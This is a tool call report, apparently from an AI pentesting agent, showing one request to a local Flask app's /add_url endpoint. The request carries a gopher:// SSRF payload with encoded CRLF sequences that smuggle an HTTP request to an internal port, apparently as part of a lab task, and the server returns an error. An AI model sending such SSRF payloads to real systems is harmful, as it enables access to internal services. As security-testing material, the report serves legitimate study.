# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Call ID**: 3JWmN2CHKwY56D0W4EA5ETotuGz

## Parameters

Parameter generation took **8.13s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:5003/add_url",
    "method": "POST",
    "post-params": "url=gopher://127.0.0.1:80/_%0d%0aGET%20/%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0a%0d%0a",
    "show-request": "yes",
    "timeout": 10,
    "redirect-times": 3,
    "https": "auto"
  },
  "call_expectations": "~3s, success when response confirms gopher protocol handling pattern same as file:// rejection"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=gopher://127.0.0.1:80/_%0d%0aGET%20/%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0a%0d%0a
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/add_url
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/add_url)
[info] request packet (371 bytes):
POST /add_url HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 124
Content-Type: application/x-www-form-urlencoded

url=gopher%3A%2F%2F127.0.0.1%3A80%2F_%250d%250aGET%2520%2F%2520HTTP%2F1.1%250d%250aHost%3A%2520127.0.0.1%250d%250a%250d%250a
[info] remote 127.0.0.1:5003 is open
[info] dns: 146ns, connect: 152.828µs, server: 33.367717ms, total: 44.898306ms
[info] response: HTTP/1.1 200 OK (body size: 61)
[info] request packet [size:371] saved to /home/djx/yakit-projects/temp/http-request-3812527500.txt
[info] response packet [size:226] saved to /home/djx/yakit-projects/temp/http-response-173895467.txt
[info] response packet (226 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 02:32:48 GMT
Content-Type: application/json
Connection: close
Content-Length: 61

{
  "message": "Error in saving URL..",
  "success": false
}

``````````

## STDERR

(empty)
